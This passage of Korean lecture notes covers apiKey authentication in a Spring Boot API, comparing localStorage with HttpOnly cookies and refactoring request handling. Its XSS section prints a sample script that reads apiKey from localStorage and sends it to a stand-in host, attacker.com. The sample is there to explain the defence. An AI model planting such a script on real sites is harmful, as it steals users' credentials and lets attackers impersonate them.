| 일반 JS 변수 | 사라짐 (다시 로그인해야 함) |
| 로컬 스토리지 (`localStorage.setItem`) | 남아 있음 (개발자 도구 → 애플리케이션 → 로컬 스토리지에서 확인) |

로컬 스토리지 방식은 요청마다 **직접** 헤더에 넣어야 합니다.

```js
const apiKey = localStorage.getItem("apiKey");
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
    headers: { Authorization: `Bearer ${apiKey}` }
});
```

### 42~43강: XSS 공격

- **XSS(Cross Site Scripting)**: 게시글 본문 같은 곳에 `<script>`를 심어서, 그 글을 보는 **다른 사람 브라우저**에서 실행시키는 공격.
- 타임리프 `th:text`, 리액트 `{content}`는 기본으로 막아 줍니다(HTML 이스케이프). `th:utext`, `dangerouslySetInnerHTML`은 안 막습니다.
- 글에 굵은 글씨·이미지·스타일을 허용하려고 이스케이프를 끄면, 필터링에 허점이 하나만 있어도 뚫립니다.

```html
<script>
  const apiKey = localStorage.getItem('apiKey');   // JS로 꺼낼 수 있으니
  if (apiKey) new Image().src = `https://attacker.com/steal?apiKey=${apiKey}`;   // 해커 서버로 전송
</script>
```

43강 시나리오: 해커가 5번 글에 이 스크립트를 심음 → 로그인 안 한 11번 회원은 apiKey가 없어서 피해 없음 → 로그인한 1, 7, 9번 회원이 글을 보는 순간 apiKey가 해커에게 전송 → **해커가 1, 7, 9번 회원을 사칭**.

### 44~45강: 쿠키는 자동으로 전송된다

| 구분 | 쿠키 | 로컬 스토리지 |
|---|---|---|
| 프론트에서 조작 | 가능 (**HttpOnly면 불가**) | 가능 |
| 백엔드에서 조작 | 가능 (`Set-Cookie` 헤더) | 불가 |
| 요청 시 자동 전송 | **자동** (`Cookie` 헤더) | 직접 넣어야 함 |
| 용량 | 4KB | 5~10MB |

```js
// 쿠키 방식: 헤더를 직접 안 넣어도 브라우저가 Cookie 헤더에 알아서 실어 보냄
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
  credentials: "include",   // 프론트와 백 도메인이 다를 때도 쿠키를 보내도록
});
```

45강 실습: 쿠키를 설정한 뒤 일반 form 전송이든 fetch든 요청 헤더에 `Cookie: ...; myCookie=hello`가 자동으로 붙습니다.

### 46강: HttpOnly 쿠키

- `HttpOnly` 옵션을 붙인 쿠키는 **자바스크립트로 읽을 수 없습니다.** (`document.cookie`에 안 보임)
- 그래도 브라우저는 요청할 때 자동으로 서버에 보냅니다.
- 따라서 XSS 스크립트가 실행돼도 apiKey를 꺼내 갈 수 없습니다.

> **HttpOnly 쿠키 = 로컬 스토리지의 영속성 + 자동 전송 + XSS 방어**

### 47강: 헤더와 쿠키 둘 다 받자

| 환경 | 인증 정보 전달 방법 | 이유 |
|---|---|---|
| 웹 (브라우저) | 쿠키 | 자동 전송, HttpOnly로 안전 |
| 앱 (모바일·데스크톱) | `Authorization` 헤더 | 브라우저가 아니라 쿠키가 잘 동작하지 않음 |

→ 서버는 **둘 다** 받을 수 있게 만듭니다 (51강).

---

## 48~50강: 로그인 시 apiKey 쿠키 발급

### 커밋: 로그인 시 apiKey 쿠키 생성 테스트 케이스 추가 / 로그인 시 apiKey 쿠키 생성 (48강)

처음에는 컨트롤러에서 직접 만듭니다.

```java
public RsData<MemberLoginResBody> login(
        @RequestBody @Valid MemberLoginReqBody reqBody,
        HttpServletResponse response                        // 응답 객체를 받아서
) {
    ...
    response.addCookie(new Cookie("apiKey", member.getApiKey()));   // Set-Cookie 헤더 추가
```

- 요청마다 `HttpServletRequest`(받은 편지)와 `HttpServletResponse`(보낼 편지)가 한 쌍씩 만들어집니다. 쿠키를 굽는 것은 **보낼 편지**에 적는 일입니다.

### 커밋: 쿠키 생성 코드를 Rq로 이동 (48강)

```java
// Rq
private final HttpServletResponse resp;

public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    resp.addCookie(cookie);
}

// 컨트롤러
rq.setCookie("apiKey", member.getApiKey());
```

### 커밋: 쿠키 path, httpOnly 설정 테스트 케이스 추가 / 쿠키 생성 시 path, httpOnly 설정 (49강)

```java
public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");          // 사이트 모든 경로의 요청에 쿠키를 보냄
    cookie.setHttpOnly(true);     // JS에서 못 읽음 (XSS 방어)

    resp.addCookie(cookie);
}
```

- `path`를 안 정하면 쿠키를 만든 요청 경로(`/api/v1/members`) 아래에서만 전송됩니다. `/api/v1/posts` 요청에는 안 실립니다.
- Postman 로그인 응답 → **Headers** 탭에 `Set-Cookie: apiKey=...`가 보이고, **Cookies** 탭에서 생성된 쿠키를 확인할 수 있습니다.

### 50강: 이후 모든 요청에 쿠키가 동행 (커밋 없음)

로그인 후 아무 요청(예: 글 단건 조회)의 Headers를 보면 `Cookie: apiKey=...`가 **자동으로** 들어가 있습니다.

---

## 51~52강: 쿠키로도 인증, getActor 리팩토링

### 커밋: 쿠키로 인증하는 테스트 케이스 추가 / Authorization 헤더가 없으면 쿠키의 apiKey로 인증 (51강)

테스트 `내 정보, with apiKey Cookie`: 헤더 없이 `.cookie(new Cookie("apiKey", actorApiKey))`만 보내도 200.

### 커밋 3개: getActor 리팩토링 (52강)

| 커밋 | 내용 |
|---|---|
| 052 | `req.getCookies() == null ? ... : ...` 삼항 연산자 → `Optional.ofNullable(...).orElse(new Cookie[0])` |
| 052-2 | 쿠키 찾는 코드를 `getCookieValue(name, defaultValue)`로 분리 |
| 052-3 | 헤더 읽는 코드를 `getHeader(name, defaultValue)`로 분리 |

최종 `Rq`

```java
@Component
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    private final HttpServletRequest req;
    private final HttpServletResponse resp;

    public Member getActor() {
        String apiKey;

        String headerAuthorization = getHeader("Authorization", "");

        if (!headerAuthorization.isBlank()) {                       // 1순위: Authorization 헤더 (앱)
            if (!headerAuthorization.startsWith("Bearer "))
                throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

            apiKey = headerAuthorization.substring("Bearer ".length()).trim();
        } else {                                                    // 2순위: apiKey 쿠키 (웹)
            apiKey = getCookieValue("apiKey", "");
        }

        if (apiKey.isBlank())
            throw new ServiceException("401-1", "로그인 후 이용해주세요.");

        return memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }

    private String getHeader(String name, String defaultValue) {
        return Optional
                .ofNullable(req.getHeader(name))          // 헤더가 없으면 null
                .filter(headerValue -> !headerValue.isBlank())
                .orElse(defaultValue);
    }

    private String getCookieValue(String name, String defaultValue) {
        return Arrays.stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))   // 쿠키가 하나도 없으면 null → 빈 배열
                .filter(cookie -> name.equals(cookie.getName()))
                .map(Cookie::getValue)
                .filter(value -> value != null && !value.isBlank())
                .findFirst()
                .orElse(defaultValue);
    }

    public void setCookie(String name, String value) { ... }
}
```

- **`req.getCookies()`는 쿠키가 하나도 없으면 빈 배열이 아니라 `null`** 을 돌려줍니다. 그대로 `Arrays.stream`에 넣으면 NPE가 나므로 `Optional`로 빈 배열로 바꿉니다.
- `getActor()`가 "어디서 apiKey를 찾는지"만 읽히도록 세부 작업을 `getHeader`, `getCookieValue`로 분리했습니다.

---

## 35~52강 정리

| 문제 | 해결 |
|---|---|
| `Rq`가 꼭 요청마다 만들어져야 하나? | 35강: 상태가 없고 `req`가 프록시라 싱글톤이어도 됨 |
| 권한 규칙이 컨트롤러에 흩어져 있다 | 36강: `post.checkActorCanModify(actor)` 등 엔티티 메서드 |
| 실패 케이스가 검증되지 않는다 | 37~39강: 401, 403 테스트 추가 |
| 프론트가 "나"를 알 방법이 없다 | 40강: `GET /api/v1/members/me` |
| 로컬 스토리지의 apiKey는 XSS로 탈취된다 | 41~47강: HttpOnly 쿠키가 답 |
| 웹에서 매번 헤더를 넣기 번거롭다 | 48~50강: 로그인 시 `Set-Cookie`, 이후 자동 전송 |
| 앱은 쿠키를 못 쓴다 | 51강: 헤더 우선, 없으면 쿠키 |
| `getActor`가 길고 null 처리가 지저분하다 | 52강: `Optional`, `getHeader`, `getCookieValue` |

| 인증 실패 코드 | 상황 |
|---|---|
| 401-1 | 헤더도 쿠키도 없음 → "로그인 후 이용해주세요." |
| 401-2 | `Authorization` 헤더가 `Bearer `로 시작하지 않음 |
| 401-3 | 없는 apiKey |
| 403-1 / 403-2 | 수정 / 삭제 권한 없음 |
